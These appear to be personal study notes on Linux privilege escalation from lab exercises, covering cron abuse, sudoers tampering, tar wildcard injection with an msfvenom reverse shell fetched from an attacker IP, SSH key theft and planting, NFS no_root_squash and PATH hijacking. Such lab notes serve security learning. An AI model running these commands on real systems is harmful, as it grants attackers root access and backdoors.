

### Cron Jobs by Root user

- Privilege Escalation - Cron (abusing cron job created by root user if found)

    - `ls -al`
        - found a file message with permission -rw-------
    - `cat message`
        - permission denied
        - checking if path of this file used anywhere
    - `grep -rnw /usr -e "/home/student/message"`
        ```
        /usr/local/share/copy.sh:2:cp /home/student/message /tmp/message
        ```
        - found it in copy.sh sexond line, its copying itself into /tmp/message
    - `ls -al /usr/local/share/copy.sh`
        ```
        -rwxrwxrwx 1 root root 74 Sep 23  2018 /usr/local/share/copy.sh
        ```
    - `cat /usr/local/share/copy.sh`
        ```
        #! /bin/bash
        cp /home/student/message /tmp/message
        chmod 644 /tmp/message
        ```
    - `printf '#!bin/bash\necho "student ALL=NOPASSWD:ALL" >> /etc/sudoers' > /usr/local/share/copy.sh`
        - we addedd permission for student in sudoers
        - once cron job is run we can sudo and get root
    - `sudo su`

- Privilege Escalation  - Cron (Utilising writable foleder in `PATH` variable)
    - `cat /etc/crontab`
        ```
        PATH=/home/user:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

        # m h dom mon dow user  command
        17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
        25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
        47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
        52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
        #
        * * * * * root overwrite.sh
        * * * * * root /usr/local/bin/compress.sh
        ```
        -  `echo 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash' >/home/user/overwrite.sh` > `chmod +x /home/user/overwrite.sh` > `/tmp/bash -p`

- Privilege Escalation  - Cron (File Overwrite)

    - `cat /etc/crontab`
        ```
        # m h dom mon dow user  command
        17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
        25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
        47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
        52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
        #
        * * * * * root overwrite.sh
        * * * * * root /usr/local/bin/compress.sh
        ```
        - `cat /usr/local/bin/compress.sh`
        ```
        #!/bin/sh
        cd /home/user
        tar czf /tmp/backup.tar.gz *
        ```
        - `echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' >> /usr/local/bin/overwrite.sh` > `/tmp/bash -p`

- Privilege Escalation  - Cron (Wildcard Injection)

    - `cat /etc/crontab` > `cat /usr/local/bin/compress.sh`
        ```
        #!/bin/sh
        cd /home/user
        tar czf /tmp/backup.tar.gz *
        ```
        - `msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.17.107.227 LPORT=4444 -f elf -o reverseshell.elf` > `python -m http.server 80`
        - `wget http://10.17.107.227/reverseshell.elf -P /tmp/` > `mv /tmp/reverseshell.elf /home/user/`
        - `touch /home/user/--checkpoint=1`
        - `touch /home/user/--checkpoint-action=exec=reverseshell.elf`
        - Now we can listen on our machine, when cron job would run we get root
        - `nc -nlvp 4444`

### SSH Keys or Password in config files

- Public and private keys are generally stored in one of the following locations:
    - `/root/.ssh/`
    - `/home/user_name/.ssh/` (users home directory)
    - `/etc/ssh/`
    - In the paths specified in the `/etc/ssh/ssh_config` or `/etc/ssh/sshd_config` config files

-  The following command can be used to identify any existing public or private keys and their permissions:
    - `ls -la /home /root /etc/ssh /home/*/.ssh/`
    - `find / -name authorized_keys 2> /dev/null`
    - `locate id_rsa` / `locate id_dsa` / `find / -name id_rsa 2> /dev/null` / `find / -name id_dsa 2> /dev/null`
    - `cat /home/*/.ssh/id_rsa` / `cat /home/*/.ssh/id_dsa`
    - `cat /etc/ssh/ssh_config` / `cat /etc/sshd/sshd_config`
    - `cat ~/.ssh/authorized_keys` / `cat ~/.ssh/identity.pub` / `cat ~/.ssh/identity` / `cat ~/.ssh/id_rsa.pub` / `cat ~/.ssh/id_rsa` / `cat ~/.ssh/id_dsa.pub` / `cat ~/.ssh/id_dsa`



- Two ways to exploit

    - `Accessing readable private SSH keys and using them to authenticate`
        - find private key
        - copy the conetent of it or else get it transfered ot our attacker machine
        - create a file and copy the contetnt in it
        - it needs to be only readable and writable only by its owner
            - `chmod 600 key_name`
        - finally login as the that user
            - `ssh -i key_name user_name@X.X.X.X`

    - `Accessing writable public SSH keys and adding your own one to them to authenticate`
        - The `authorized_keys` file in SSH specifies the SSH keys that can be used for logging into the user account for which the file is configured. 
        - So If the authorized_keys file is writable `rwxrwxrwx` to the current user, `this can be exploited by adding additional authorized keys.`
        - So We simply need to generate new public and private key pair, then copy the public key into server's `authorised keys` file
            - In case we already have ssh access we can simply do by using `ssh-copy-id`
                - `ssh-copy-id user_name@X.X.X.X`
            - or we can also simply by using cat to output the contents of the id_rsa.pub file and redirect it to the authorized_keys file
                - `cat ~/.ssh/id_rsa.pub | ssh user_name@X.X.X.X "cat >> /home/user_name/.ssh/authorized_keys"`


[EXAMPLE](https://0xdf.gitlab.io/2023/01/21/htb-updown.html#ssh)
```
# Fortunately, in developer’s .ssh directory, there’s an RSA key-pair:

developer@updown:/home/developer/.ssh$ ls
authorized_keys  id_rsa  id_rsa.pub

# The public key matches the authorized_keys file, can be checked using md5sum

developer@updown:/home/developer/.ssh$ md5sum authorized_keys  id_rsa.pub 
4ecdaf650dc5b78cb29737291233fe99  authorized_keys
4ecdaf650dc5b78cb29737291233fe99  id_rsa.pub

# So the private key should be good enough to get a shell as developer, and it does:

oxdf@hacky$ vim ~/keys/updown-developer
oxdf@hacky$ chmod 600 ~/keys/updown-developer
oxdf@hacky$ ssh -i ~/keys/updown-developer developer@siteisup.htb
...[snip]...
developer@updown:~$

```

### Misconfigured NFS (Network File Sharing)

- check for `“no_root_squash” ` in `/etc/exports` file

    ```
    karen@ip-10-10-17-59:/$ `cat /etc/exports`

    # /etc/exports: the access control list for filesystems which may be exported
    #               to NFS clients.  See exports(5).
    #
    # Example for NFSv2 and NFSv3:
    # /srv/homes       hostname1(rw,sync,no_subtree_check) hostname2(ro,sync,no_subtree_check)
    #
    # Example for NFSv4:
    # /srv/nfs4        gss/krb5i(rw,sync,fsid=0,crossmnt,no_subtree_check)
    # /srv/nfs4/homes  gss/krb5i(rw,sync,no_subtree_check)
    #
    /home/backup *(rw,sync,insecure,no_root_squash,no_subtree_check)
    /tmp *(rw,sync,insecure,no_root_squash,no_subtree_check)
    /home/ubuntu/sharedfolder *(rw,sync,insecure,no_root_squash,no_subtree_check)
    ```
- If the `“no_root_squash”` option is present on a writable share, we can create an executable with SUID bit set and run it on the target system

    - Enumerate mountable shares from our attacking machine.
        - `showmount -e 10.10.17.59`

    - we can mount above shares, we are interested in `no_root_sqash` so will mount /home/backup
     - `mkdir /tmp/targetsharebackup` > `mount -o rw 10.10.17.59:/home/backup /tmp/targetsharebackup `

    - Now since As we can set SUID bits, a simple executable that will run /bin/bash on the target system will do the job.
     - `cd /tmp/targetsharebackup` 

        ```
        ┌──(root㉿kali)-[/tmp/targetsharebackup]
        └─# `nano nfc.c`  

        #include<unistd.h>
        void main (){
        setuid(0);
        setgid(0);
        system("/bin/bash");
        }
        ```
    - Complie the code to create executable and give SUID permission
     - `gcc nfc.c -o nfs` > `chmod u+s nfs`
            
    - get back to Target machine You will see below that both files (nfs.c and nfs are present on the target system. We have worked on the mounted share so there was no need to transfer them).

    - run the binary and get Root access
        - ``./home/backup/nfs`` > `id`

### PATH writable folder

Conditions Required
    - There should be a file wih SUID permission created by root user.
    - This file should be executing some other file of which absolute path is not mentioned , therfore it will look for PATH vairable for this file
        ```
        ┌──(root㉿kali)-[/home/kali/Desktop]
        └─# `cat testelf_code.c` 
        #include<unistd.h>
        void main (){
        setuid(0);
        setgid(0);
        system("thm");
        }
        ```
    - you should have write privileges to folder in PATH
    - you can then create `thm` file in that folder  put malicious code in it
    ```
    ┌──(user㉿kali)-[/tmp]
    └─$ `echo "/bin/bash" > thm`
    ```
    - you can then give it rwx permission
        - ``chmod 777 thm``
    - further you can execute the SUID binary and get root access
        - ``./testelf` > `id`

